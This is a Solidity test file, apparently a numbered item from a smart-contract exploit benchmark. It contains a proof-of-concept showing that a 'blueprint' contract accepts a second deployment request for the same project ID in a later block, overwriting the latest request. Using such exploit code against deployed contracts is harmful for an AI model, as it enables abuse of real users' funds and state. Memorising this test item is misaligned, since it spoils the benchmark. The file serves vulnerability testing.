// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address user = address(0xB0B);
        _victim(user);
        _attacker(user);

        bytes32 pid = keccak256("testProject");
        string memory base64Proposal = "proposal";
        string memory serverURL1 = "https://server1.com";
        string memory serverURL2 = "https://server2.com";

        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL1);

        // Advance to next block to test the same-block assumption
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);

        vm.prank(user);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL2);

        // If we reach here, the second call succeeded (vulnerability exists)
        assertTrue(req2 != req1, "request IDs should differ");
        assertEq(blueprint.getLatestDeploymentRequestID(user), req2, "latest should be req2");
    }
}
